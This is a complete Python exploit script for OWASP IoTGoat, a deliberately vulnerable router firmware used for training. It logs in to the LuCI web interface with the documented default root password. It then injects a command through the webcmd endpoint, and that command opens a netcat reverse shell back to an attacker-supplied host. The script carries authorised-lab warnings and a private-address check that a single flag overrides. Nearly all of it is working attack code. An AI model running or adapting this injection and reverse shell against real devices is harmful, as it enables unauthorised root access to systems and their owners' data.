#!/usr/bin/env python3
"""
iotgoat_rce.py - Authenticated command-injection exploit for OWASP IoTGoat.

Exploits the documented OS command-injection flaw (CWE-78) in the IoTGoat LuCI
web interface at /cgi-bin/luci/admin/iotgoat/cmdinject. The handler passes user
input to a shell that runs as root, so an injected command yields remote code
execution and a root reverse shell.

    FOR AUTHORISED USE ONLY, AGAINST YOUR OWN ISOLATED IoTGoat LAB DEVICE.
    IoTGoat is a deliberately vulnerable training target. Running this against
    any system you do not own and have explicit permission to test is illegal.

Lab usage:
    1. Start a listener on the attacker:   nc -lvnp 4444
    2. Run:  python3 iotgoat_rce.py --target 192.168.1.1 \
                 --lhost 192.168.1.50 --lport 4444

The target defaults to the lab address 192.168.1.1 and the script refuses to
run against a non-private address unless --i-own-this-target is given.
"""
import argparse
import ipaddress
import sys
import urllib.parse

try:
    import requests
    import urllib3
    urllib3.disable_warnings()
except ImportError:
    sys.exit("This script needs the 'requests' library:  pip install requests")

BANNER = r"""
  IoTGoat command-injection exploit  --  authorised lab use only
  Target class: OWASP IoTGoat (deliberately vulnerable training firmware)
"""

# The LuCI action that is vulnerable on IoTGoat: webcmd() reads the "cmd"
# form value and runs it directly via io.popen() as root. The "/cmdinject"
# path is only the template page that POSTs here.
CMDINJECT_PATH = "/cgi-bin/luci/admin/iotgoat/webcmd"
LOGIN_PATH = "/cgi-bin/luci"


def is_lab_target(host: str) -> bool:
    """True if host is a private/loopback address safe for an isolated lab."""
    try:
        ip = ipaddress.ip_address(host)
        return ip.is_private or ip.is_loopback
    except ValueError:
        # hostnames can't be validated here; caller must assert ownership
        return False


def reverse_shell_payload(lhost: str, lport: int) -> str:
    """BusyBox/ash-compatible reverse shell, injected after a ';'."""
    return (
        "rm -f /tmp/f; mkfifo /tmp/f; "
        "cat /tmp/f | /bin/sh -i 2>&1 | "
        f"nc {lhost} {lport} > /tmp/f"
    )


def login(session, base, username, password):
    """Authenticate to LuCI and keep the sysauth session cookie."""
    data = {"luci_username": username, "luci_password": password}
    r = session.post(base + LOGIN_PATH, data=data, allow_redirects=False,
                     verify=False, timeout=15)
    if "sysauth" in session.cookies.get_dict() or r.status_code in (302, 303):
        print(f"[+] Authenticated to LuCI as '{username}'")
        return True
    print("[-] LuCI login failed - check the admin credentials")
    return False


def inject(session, base, command):
    """Send the injected command to the cmdinject endpoint."""
    payload = {"cmd": command}  # webcmd() runs this directly via io.popen()
    url = base + CMDINJECT_PATH
    print(f"[*] Injecting via {CMDINJECT_PATH}")
    try:
        session.post(url, data=payload, verify=False, timeout=8)
    except requests.exceptions.ReadTimeout:
        # a reverse shell blocks the request - a timeout is expected/good
        pass


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--target", default="192.168.1.1", help="IoTGoat IP (lab)")
    ap.add_argument("--port", type=int, default=443, help="LuCI port")
    ap.add_argument("--scheme", default="https", choices=["http", "https"])
    ap.add_argument("--username", default="root", help="LuCI admin user")
    ap.add_argument("--password", default="iotgoathardcodedpassword",
                    help="LuCI admin password (IoTGoat documented default)")
    ap.add_argument("--lhost", required=True, help="attacker IP for the shell")
    ap.add_argument("--lport", type=int, default=4444, help="listener port")
    ap.add_argument("--i-own-this-target", action="store_true",
                    help="assert you own/are authorised to test this target")
    args = ap.parse_args()

    print(BANNER)
    if not is_lab_target(args.target) and not args.i_own_this_target:
        sys.exit("[-] Refusing to run: target is not a private lab address.\n"
                 "    Use --i-own-this-target only for a host you are "
                 "authorised to test.")

    base = f"{args.scheme}://{args.target}:{args.port}"
    s = requests.Session()
    print(f"[*] Target {base}")

    if not login(s, base, args.username, args.password):
        sys.exit(1)

    print(f"[*] Make sure a listener is running:  nc -lvnp {args.lport}")
    inject(s, base, reverse_shell_payload(args.lhost, args.lport))
    print("[+] Payload sent. Check your listener for a root shell (id -> uid=0).")


if __name__ == "__main__":
    main()
